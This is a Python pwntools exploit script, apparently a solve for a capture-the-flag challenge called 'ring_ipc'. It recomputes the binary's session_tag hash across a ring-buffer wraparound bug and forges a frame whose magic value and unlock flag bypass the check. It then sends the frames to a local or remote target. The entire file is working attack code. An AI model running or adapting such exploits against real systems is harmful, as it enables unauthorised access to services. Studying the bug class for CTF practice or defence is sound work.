#!/usr/bin/env python3
"""ring_ipc: wrap the 256-byte ring so session_tag uses rol5 path, then align magic."""
from __future__ import annotations

import argparse
import struct
from typing import List, Tuple

from pwn import context, log, process, remote

RING = 0x52494E47  # "RING"
FLAGS_UNLOCK = 0x8001
DECOY = 0xDEADC0DE


def rol(v: int, n: int) -> int:
    v &= 0xFFFFFFFF
    return ((v << n) | (v >> (32 - n))) & 0xFFFFFFFF


def apply_payload(tag: int, ring: bytearray, write_pos: int, payload: bytes) -> Tuple[int, int]:
    """Write payload into ring (wrapped) and update session_tag like the binary."""
    pos = write_pos
    for b in payload:
        ring[pos] = b
        pos = (pos + 1) & 0xFF
    end = write_pos + len(payload)  # unwrapped end (no mask) — the bug
    i = write_pos
    while i < end:
        b = ring[i & 0xFF]
        if i > 0xFF:
            tag = rol(tag, 5) ^ ((b + 0x3D) & 0xFFFFFFFF)
        else:
            tag = rol(tag, 3) ^ b
        i += 1
    return tag & 0xFFFFFFFF, pos


def make_frame(magic: int, flags: int, payload: bytes) -> str:
    hdr = struct.pack("<IHH", magic, len(payload), flags)
    assert magic != DECOY
    return (hdr + payload).hex()


def build_frames() -> List[str]:
    ring = bytearray(256)
    tag = 0x1337BEEF
    write_pos = 0

    # Frame 1: advance write_pos so a second frame can cross 0x100.
    p1 = bytes(200)
    tag, write_pos = apply_payload(tag, ring, write_pos, p1)
    f1 = make_frame(0x11111111, 0, p1)

    # Frame 2: cross 0x100 with flags=0x8001; magic chosen after hashing.
    need = 0x101 - write_pos
    assert need > 0
    p2 = bytes(max(need, 32))  # zeros; enough to get end > 0x100
    tag_before = tag
    tag_after, write_pos = apply_payload(tag, ring, write_pos, p2)
    magic = tag_after ^ RING
    assert magic != DECOY
    f2 = make_frame(magic, FLAGS_UNLOCK, p2)

    log.info(f"write_pos after f1={200}, end_f2={200 + len(p2)}, tag {tag_before:#x} -> {tag_after:#x}, magic={magic:#x}")
    return [f1, f2]


def talk(io) -> bytes:
    frames = build_frames()
    io.recvuntil(b"empty line to finish):")
    for i, fr in enumerate(frames):
        io.recvuntil(b"> ")
        io.sendline(fr.encode())
    io.recvuntil(b"> ")
    io.sendline(b"")  # finish (or third prompt after 2 frames — binary breaks at 3)
    # After 2 frames it continues to ask until 3 or empty; we already may have exited loop at 3.
    # With 2 frames, loop continues for frame[2]; send empty.
    data = io.recvall(timeout=2)
    return data


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host")
    ap.add_argument("--port", type=int)
    ap.add_argument("--local", action="store_true")
    args = ap.parse_args()
    context.log_level = "info"

    if args.local or not args.host:
        io = process("/home/sxy/data/work/arena.ctf.tg/pwn/the-darknova--ring-ipc/files/ring_ipc")
    else:
        io = remote(args.host, args.port)

    out = talk(io)
    print(out.decode(errors="replace"))
    io.close()


if __name__ == "__main__":
    main()
